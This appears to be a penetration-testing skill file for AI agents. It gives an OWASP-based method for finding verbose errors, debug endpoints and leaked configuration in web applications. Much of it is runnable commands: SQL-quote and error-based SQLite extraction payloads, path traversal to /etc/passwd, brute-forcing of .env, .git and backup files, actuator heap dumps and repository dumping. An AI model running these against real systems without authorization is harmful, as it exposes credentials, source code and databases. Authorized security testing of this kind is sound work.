---
name: error-handling-info-disclosure
description: Systematic methodology for triggering verbose error messages, discovering debug endpoints, extracting sensitive data from responses, and identifying information leakage across web application layers. Covers OWASP WSTG-ERRH-01, WSTG-ERRH-02, and WSTG-INFO-05. Use when testing for verbose error messages, debug endpoints, stack trace exposure, or information leakage in web applications.
---

# Error Handling and Information Disclosure Testing

## Purpose

Web applications that expose detailed error messages, stack traces, debug
interfaces, or server metadata give attackers a significant advantage.
Information disclosure reduces the effort required to find and exploit
vulnerabilities by revealing framework versions, database types, internal
paths, source code fragments, and configuration details.

This skill provides a structured approach to uncovering these leaks across
all common technology stacks and response channels (HTTP headers, HTML
bodies, JavaScript source maps, backup files, and API responses).

All testing requires **written authorization** from the application owner.

## Prerequisites

| Requirement | Notes |
|---|---|
| **curl** >= 7.80 | HTTP requests with full header control |
| **Burp Suite** / **ZAP** | Intercepting proxy for request manipulation |
| **ffuf** >= 2.0 | Directory and file fuzzing |
| **nuclei** >= 3.0 | Template-based scanning for known disclosure patterns |
| **nmap** >= 7.90 | Service and version fingerprinting |
| **whatweb** | Technology fingerprinting |
| **jq** | JSON response parsing |
| Wordlists | SecLists for path and parameter fuzzing |

## Core Workflow

### Phase 1 -- Triggering Verbose Error Messages

Send deliberately malformed input to provoke detailed error responses.

```bash
# Type mismatch -- send string where integer expected
curl -sk "https://TARGET/api/users/abc" -H "Accept: application/json"
curl -sk "https://TARGET/product?id=AAAA"
curl -sk "https://TARGET/api/v1/items/-1"
curl -sk "https://TARGET/api/v1/items/99999999999999999999"

# SQL error triggering -- single quote injection
curl -sk "https://TARGET/search?q=test'"
curl -sk "https://TARGET/product?id=1'"
curl -sk "https://TARGET/login" -d "username=admin'&password=test"
curl -sk "https://TARGET/api/users?sort=name;--"

# Malformed JSON body
curl -sk "https://TARGET/api/data" \
  -H "Content-Type: application/json" \
  -d '{"key": INVALID}'

curl -sk "https://TARGET/api/data" \
  -H "Content-Type: application/json" \
  -d '{"key": "value"'

# Malformed XML body
curl -sk "https://TARGET/api/xml" \
  -H "Content-Type: application/xml" -d '<root><unclosed>'

# Unexpected HTTP methods
curl -sk -X DELETE "https://TARGET/"
curl -sk -X TRACE "https://TARGET/"

# Oversized input
python3 -c "print('A'*100000)" | curl -sk "https://TARGET/search" -d "q@-"

# Null bytes and special characters
curl -sk "https://TARGET/file?name=test%00.php"
curl -sk "https://TARGET/path/%2e%2e/%2e%2e/etc/passwd"

# Trigger 404/500 with platform-specific extensions
curl -sk "https://TARGET/nonexistent.php"
curl -sk "https://TARGET/nonexistent.asp"
curl -sk "https://TARGET/nonexistent.jsp"
curl -sk "https://TARGET/%"
```

### Phase 2 -- Stack Trace Analysis

Each framework reveals different information in its stack traces.

```bash
# Java / Spring Boot -- look for:
#   - Package names (com.company.app.controller)
#   - Class and method names
#   - Line numbers
#   - Spring version
#   - Hibernate/JPA details in SQL errors
curl -sk "https://TARGET/api/test'" | grep -iE \
  "java\.|javax\.|springframework|hibernate|Exception|\.java:[0-9]+"

# .NET / ASP.NET -- look for:
#   - Namespace and class names
#   - Physical file paths (C:\inetpub\...)
#   - .NET version, IIS version
#   - SQL Server error messages
#   - Web.config snippets in YSOD (Yellow Screen of Death)
curl -sk "https://TARGET/test.aspx?id='" | grep -iE \
  "System\.|Microsoft\.|\.cs:line|Server Error|stack trace|\.aspx"

# PHP -- look for:
#   - File paths (/var/www/html/...)
#   - PHP version
#   - Function names and arguments
#   - Database connection strings
#   - include/require paths
curl -sk "https://TARGET/index.php?id='" | grep -iE \
  "Fatal error|Warning|Notice|Stack trace|\.php on line|mysql_|PDO"

# Python / Django / Flask -- look for:
#   - Module paths
#   - settings.py values
#   - SECRET_KEY in debug pages
#   - Database URIs
#   - Traceback with full source context
curl -sk "https://TARGET/api/test'" | grep -iE \
  "Traceback|File \"|\.py\"|Django|Flask|Internal Server Error"

# Node.js / Express -- look for:
#   - node_modules paths
#   - Package versions
#   - Error.stack output
#   - Environment variables
curl -sk "https://TARGET/api/test'" | grep -iE \
  "node_modules|at Object\.|at Function\.|TypeError|ReferenceError|\.js:[0-9]+"

# Ruby on Rails -- look for ActionController, ActiveRecord, gem versions
curl -sk "https://TARGET/test'" | grep -iE \
  "ActionController|ActiveRecord|\.rb:[0-9]+|Rails|Rack"

# Extracting database type from SQL errors
curl -sk "https://TARGET/search?q='" 2>&1 | grep -iE \
  "mysql|mariadb|postgresql|oracle|sqlite|mssql|ORA-|PG::"
```

### Phase 3 -- Debug Endpoint Discovery

```bash
# Common debug and admin endpoints
ENDPOINTS=(
  "debug" "trace" "status" "health" "info" "metrics"
  "server-status" "server-info"
  "actuator" "actuator/env" "actuator/health" "actuator/info"
  "actuator/beans" "actuator/configprops" "actuator/mappings"
  "actuator/heapdump" "actuator/threaddump" "actuator/prometheus"
  "phpinfo.php" "info.php" "test.php"
  "elmah.axd" "trace.axd"
  "__debug__" "_debug_toolbar" "console"
  "graphql" "graphiql" "swagger-ui" "swagger-ui.html" "api-docs"
  "openapi.json" "swagger.json" "docs" "redoc"
  "adminer.php" "phpmyadmin"
  ".env" ".env.local" ".env.production"
  "web.config" "wp-config.php.bak" "Dockerfile" "docker-compose.yml"
  "package.json" "composer.json" "Gemfile" "requirements.txt"
  "robots.txt" "sitemap.xml" "crossdomain.xml"
  ".well-known/security.txt" "wp-json/wp/v2/users"
)

for ep in "${ENDPOINTS[@]}"; do
  code=$(curl -sk -o /dev/null -w "%{http_code}" "https://TARGET/$ep")
  if [ "$code" != "404" ] && [ "$code" != "000" ]; then
    echo "[HTTP $code] /$ep"
  fi
done | tee debug_endpoints.txt

# ffuf directory brute-force
ffuf -u "https://TARGET/FUZZ" \
  -w /usr/share/seclists/Discovery/Web-Content/common.txt \
  -mc 200,301,302,403,500 -o ffuf_results.json -of json

# Spring Boot Actuator deep scan
for act in env health info beans configprops mappings heapdump threaddump; do
  code=$(curl -sk -o /dev/null -w "%{http_code}" "https://TARGET/actuator/$act")
  [ "$code" != "404" ] && echo "[HTTP $code] /actuator/$act"
done

# Django debug mode detection
curl -sk "https://TARGET/nonexistent-path-xyz" | \
  grep -i "You're seeing this error because you have DEBUG = True"

# PHP info page extraction
curl -sk "https://TARGET/phpinfo.php" | grep -iE \
  "PHP Version|System|Server API|Document Root|SERVER_SOFTWARE"

# Apache server-status / server-info
curl -sk "https://TARGET/server-status" | head -30
curl -sk "https://TARGET/server-info" | head -30
```

### Phase 4 -- Source Map and JavaScript Analysis

```bash
# Detect JavaScript source map references
curl -sk "https://TARGET/" | grep -oE 'src="[^"]*\.js"' | \
  sed 's/src="//;s/"//' | while read js; do
    # Normalize URL
    [[ "$js" == /* ]] && js="https://TARGET$js"
    [[ "$js" != http* ]] && js="https://TARGET/$js"

    # Check for sourceMappingURL directive
    map_ref=$(curl -sk "$js" | grep -oP '//# sourceMappingURL=\K\S+')
    if [ -n "$map_ref" ]; then
      echo "[SOURCE MAP] $js -> $map_ref"
    fi

    # Check for .map file alongside .js
    map_url="${js}.map"
    code=$(curl -sk -o /dev/null -w "%{http_code}" "$map_url")
    if [ "$code" = "200" ]; then
      echo "[SOURCE MAP] $map_url (accessible)"
    fi
  done | tee source_maps.txt

# Download and extract source from a .map file
curl -sk "https://TARGET/static/js/main.js.map" | \
  python3 -c "
import json, sys, os
data = json.load(sys.stdin)
for i, src in enumerate(data.get('sources', [])):
    content = data.get('sourcesContent', [None]*len(data['sources']))
    if i < len(content) and content[i]:
        path = f'extracted/{src}'
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, 'w') as f:
            f.write(content[i])
        print(f'  Extracted: {path}')
"

# Scan JavaScript for hardcoded secrets
curl -sk "https://TARGET/static/js/app.js" | grep -iE \
  "api[_-]?key|secret|token|password|auth|credential|AWS|AKIA" | head -20
```

### Phase 5 -- HTTP Header Information Leakage

```bash
# Capture all response headers
curl -sI "https://TARGET/" | tee response_headers.txt

# Check for server identification headers
curl -sI "https://TARGET/" | grep -iE \
  "^Server:|^X-Powered-By:|^X-AspNet-Version:|^X-AspNetMvc-Version:"

# Additional revealing headers
curl -sI "https://TARGET/" | grep -iE \
  "^X-Runtime:|^X-Request-Id:|^X-Debug:|^X-Generator:|^X-Drupal|^X-Varnish"

# Check Via header (reveals proxies)
curl -sI "https://TARGET/" | grep -i "^Via:"

# Probe different paths for inconsistent headers
for path in / /api/ /admin/ /static/; do
  echo "=== $path ==="
  curl -sI "https://TARGET$path" | grep -iE "^Server:|^X-Powered"
done

# Check OPTIONS response for allowed methods
curl -sI -X OPTIONS "https://TARGET/"
```

### Phase 6 -- HTML Comments and Hidden Fields

```bash
# Extract HTML comments and filter for sensitive content
curl -sk "https://TARGET/" | grep -oP '<!--[\s\S]*?-->' | head -30
curl -sk "https://TARGET/" | grep -oP '<!--[\s\S]*?-->' | \
  grep -iE "todo|fixme|password|key|secret|version|debug|admin"

# Extract hidden form fields and check for sensitive values
curl -sk "https://TARGET/" | \
  grep -oP '<input[^>]*type=["\x27]hidden["\x27][^>]*>' | \
  grep -iE "debug|admin|role|token|key|secret"

# Scan multiple pages for comment density
for page in "/" "/login" "/about" "/contact" "/register"; do
  comments=$(curl -sk "https://TARGET$page" | grep -cP '<!--')
  [ "$comments" -gt 0 ] && echo "$page: $comments comments"
done
```

### Phase 7 -- Directory Listing and Backup File Discovery

```bash
# Check for directory listing
for dir in / /images/ /uploads/ /static/ /assets/ /backup/ /logs/ /tmp/; do
  curl -sk "https://TARGET$dir" | \
    grep -qi "index of\|directory listing\|parent directory" && \
    echo "[DIR LISTING] $dir"
done

# Backup and sensitive file discovery
BACKUP_FILES=(
  ".git/HEAD" ".git/config" ".svn/entries" ".svn/wc.db"
  ".env" ".env.bak" ".env.old" ".env.local"
  ".htaccess" ".htpasswd"
  "web.config" "web.config.bak"
  "wp-config.php" "wp-config.php.bak" "wp-config.php.swp" "wp-config.php~"
  "config.php" "config.php.bak" "database.yml" "settings.py"
  "local_settings.py" "config.json" "config.yaml"
  ".DS_Store" "dump.sql" "database.sql" "backup.sql"
  "backup.tar.gz" "backup.zip" "site.zip"
  "error.log" "access.log" "debug.log"
)

for f in "${BACKUP_FILES[@]}"; do
  code=$(curl -sk -o /dev/null -w "%{http_code}" "https://TARGET/$f")
  if [ "$code" = "200" ]; then
    size=$(curl -sk "https://TARGET/$f" | wc -c)
    echo "[FOUND $code] /$f ($size bytes)"
  elif [ "$code" = "403" ]; then
    echo "[FORBIDDEN] /$f (exists but restricted)"
  fi
done | tee backup_files.txt

# .git directory enumeration (if .git/HEAD accessible)
curl -sk "https://TARGET/.git/HEAD"
# If returns "ref: refs/heads/main" then repo is exposed
curl -sk "https://TARGET/.git/config"
curl -sk "https://TARGET/.git/logs/HEAD" | head -20

# Use git-dumper if .git is exposed
# pip install git-dumper
# git-dumper https://TARGET/.git/ /tmp/dumped-repo

# ffuf for backup file extensions
ffuf -u "https://TARGET/FUZZ" \
  -w /usr/share/seclists/Discovery/Web-Content/common.txt \
  -e .bak,.old,.swp,.tmp,~,.save,.orig,.conf,.config,.sql,.zip,.tar.gz \
  -mc 200 -o ffuf_backups.json -of json
```

### Phase 8 -- API Error Verbosity Testing

```bash
# Send requests with missing required fields
curl -sk "https://TARGET/api/v1/users" \
  -H "Content-Type: application/json" -d '{}'

# Send wrong data types
curl -sk "https://TARGET/api/v1/users" \
  -H "Content-Type: application/json" \
  -d '{"age": "not_a_number", "email": 12345}'

# Exceed field length limits
curl -sk "https://TARGET/api/v1/users" \
  -H "Content-Type: application/json" \
  -d "{\"name\": \"$(python3 -c "print('A'*10000)")\"}"

# Request nonexistent API versions
curl -sk "https://TARGET/api/v99/users"

# Request with invalid authentication
curl -sk "https://TARGET/api/v1/users" -H "Authorization: Bearer invalid_token"

# Request with invalid Content-Type
curl -sk "https://TARGET/api/v1/users" \
  -H "Content-Type: application/xml" -d '<user></user>'

# GraphQL introspection and error probing
curl -sk "https://TARGET/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query": "{__schema{types{name}}}"}'

curl -sk "https://TARGET/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query": "{nonexistentField}"}'

# Check error format consistency
curl -sk "https://TARGET/api/v1/nonexistent" | python3 -m json.tool

# Force rate limit errors (observe verbose response)
for i in $(seq 1 50); do
  curl -sk -o /dev/null -w "%{http_code} " "https://TARGET/api/v1/users"
done
```

### Phase 9 -- Custom Error Page Completeness

```bash
# Trigger various HTTP error codes and inspect responses for leaks
for code_path in "/%00" "/nonexistent" "/very/deep/nonexistent/path.html"; do
  status=$(curl -sk -o /dev/null -w "%{http_code}" "https://TARGET$code_path")
  body=$(curl -sk "https://TARGET$code_path")
  has_trace=$(echo "$body" | grep -ciE "stack trace|traceback|exception")
  echo "[$status] $code_path  traces=$has_trace"
done

# Trigger 405/413/414/431 errors
curl -sk -o /dev/null -w "405: %{http_code}\n" -X PUT "https://TARGET/"
curl -sk -o /dev/null -w "414: %{http_code}\n" \
  "https://TARGET/$(python3 -c "print('A'*20000)")"
curl -sk -o /dev/null -w "431: %{http_code}\n" \
  -H "X-Custom: $(python3 -c "print('A'*20000)")" "https://TARGET/"

# Check for framework default error pages
curl -sk "https://TARGET/nonexistent" | \
  grep -iE "Whitelabel Error Page|this is the default|Welcome to nginx|Apache.*Server at"
```

## Quick Reference

| Test | Payload / Command | What It Reveals |
|---|---|---|
| SQL error trigger | `?id=1'` | Database type, query structure, table names |
| Type mismatch | `?id=abc` | Backend language, ORM, validation logic |
| Stack trace | Malformed JSON body | Framework, file paths, line numbers |
| Debug endpoint | `/actuator/env` | Environment variables, config properties |
| phpinfo | `/phpinfo.php` | PHP version, modules, document root |
| Source maps | `/static/js/app.js.map` | Original source code |
| Server header | `curl -sI` | Web server name and version |
| X-Powered-By | `curl -sI` | Application framework and version |
| Git exposure | `/.git/HEAD` | Full source code repository |
| Env file | `/.env` | Database credentials, API keys, secrets |
| Directory listing | `/uploads/` | File structure, backup files |
| HTML comments | `grep '<!--'` | Developer notes, TODO items, credentials |
| Backup files | `/config.php.bak` | Source code with credentials |
| TRACE method | `curl -X TRACE` | Request reflection, cookie theft |

## Recommended Tools

| Tool | Purpose | Install |
|------|---------|---------|
| **ffuf** | Directory and file fuzzing | `apt install ffuf` |
| **nuclei** | Template-based disclosure detection | `go install github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest` |
| **whatweb** | Technology fingerprinting | `apt install whatweb` |
| **gf** | Grep patterns for error detection | `go install github.com/tomnomnom/gf@latest` |

> See `/skills/00-tools-reference/SKILL.md` for full tool documentation.

## Constraints and Limitations

1. **WAF interference** -- Web Application Firewalls may block malformed requests before they reach the application, masking actual error handling behavior. Test from allowed IPs or with WAF in detection-only mode if possible.
2. **Error suppression in production** -- Well-configured production environments return generic errors. Findings may differ drastically between staging and production; test both if in scope.
3. **Rate limiting** -- Aggressive fuzzing for backup files and endpoints can trigger rate limits or IP bans. Throttle requests: `ffuf -rate 50`.
4. **False negatives on hidden files** -- Web servers may return 404 for files that exist if configured to deny access silently. A 403 is more informative than a 404 in this context.
5. **Source map availability** -- Modern build pipelines may strip source maps in production. Check staging or CDN origins as well.
6. **Dynamic error pages** -- Some applications return 200 with a soft error in the body. Always inspect response bodies, not just status codes.
7. **Git dumping legality** -- Even if `.git` is publicly accessible, downloading the full repository may exceed authorized scope. Confirm with the engagement rules.

## Examples

### Example 1 -- Spring Boot Actuator Exposure

```bash
# Discovery
curl -sk "https://target.com/actuator" | python3 -m json.tool
# Returns list of enabled actuator endpoints

# Extract environment variables (may include DB passwords, API keys)
curl -sk "https://target.com/actuator/env" | python3 -m json.tool | \
  grep -iE "password|secret|key|token|credential"

# Extract application mappings (full API route table)
curl -sk "https://target.com/actuator/mappings" | python3 -m json.tool | head -100

# Download heap dump (may contain in-memory secrets)
curl -sk "https://target.com/actuator/heapdump" -o heapdump.bin
# Analyze with: jhat heapdump.bin  or  Eclipse MAT

# Extract logger configuration
curl -sk "https://target.com/actuator/loggers" | python3 -m json.tool
```

### Example 2 -- Exposed .git Repository

```bash
# Confirm exposure
curl -sk "https://target.com/.git/HEAD"
# Output: ref: refs/heads/main

# Read git config for remote URLs
curl -sk "https://target.com/.git/config"

# Read recent commit log
curl -sk "https://target.com/.git/logs/HEAD" | tail -10

# Automated full dump
pip install git-dumper
git-dumper https://target.com/.git/ /tmp/target-repo
cd /tmp/target-repo && git log --oneline -20

# Search dumped source for secrets
grep -rniE "password|api_key|secret|token" /tmp/target-repo/ | head -30
```

### Example 3 -- Verbose API Error Exploitation

```bash
# Step 1: Trigger SQL error
curl -sk "https://target.com/api/products?category=1'" | python3 -m json.tool
# Response reveals: "error": "near \"'\": syntax error at line 1"
# This confirms SQLite database

# Step 2: Extract table info via error
curl -sk "https://target.com/api/products?category=1'AND 1=CAST((SELECT sql FROM sqlite_master LIMIT 1) AS INT)--"
# Error message includes the CREATE TABLE statement

# Step 3: Malformed POST reveals validation internals
curl -sk "https://target.com/api/users" \
  -H "Content-Type: application/json" \
  -d '{"email": "not-an-email"}'
# Response: {"errors": [{"field": "email", "constraint": "IsEmail",
#   "target": "UserEntity", "property": "email"}]}
# Reveals ORM entity name and validation decorators
```

### Example 4 -- PHP Information Disclosure Chain

```bash
# Step 1: Find phpinfo
curl -sk "https://target.com/phpinfo.php" | grep "PHP Version" | head -1
# Output: PHP Version 7.4.3

# Step 2: Extract document root
curl -sk "https://target.com/phpinfo.php" | grep "DOCUMENT_ROOT" | head -1
# Output: /var/www/html

# Step 3: Check for exposed configuration
curl -sk "https://target.com/wp-config.php.bak" | head -20
# Reveals database host, user, password, and table prefix

# Step 4: Trigger PHP error for path confirmation
curl -sk "https://target.com/index.php?file[]=test"
# Warning: ... in /var/www/html/index.php on line 42
```

## Troubleshooting

| Symptom | Cause | Fix |
|---|---|---|
| All requests return same generic error | Custom error handler covers all cases | Try different HTTP methods, content types, and paths |
| 403 on debug endpoints | IP-restricted or authenticated | Check if accessible from internal network or with session cookie |
| No source maps found | Build pipeline strips them | Check CDN origin, staging environment, or older cached versions |
| ffuf returns too many false positives | Wildcard/catch-all response | Use `ffuf -fc` to filter response codes or `-fs` to filter size |
| curl shows different results than browser | Missing headers or cookies | Add `-H "User-Agent: Mozilla/..."` and `-b "session=..."` |
| .git/HEAD returns 404 | File exists but web server blocks dotfiles | Check `.git/config`, `.git/description` as alternatives |
| Stack traces not appearing | Errors logged server-side only | Try monitoring `/actuator/loggers` or `/trace` for log output |
| Empty HTML comments on dynamic pages | Comments stripped by template engine | Check raw JS files and static HTML instead |
| API returns 415 Unsupported Media Type | Wrong Content-Type header | Match the expected type: `application/json`, `multipart/form-data` |
| Backup file scan too slow | Too many extensions per path | Split scan into batches; prioritize high-value targets first |
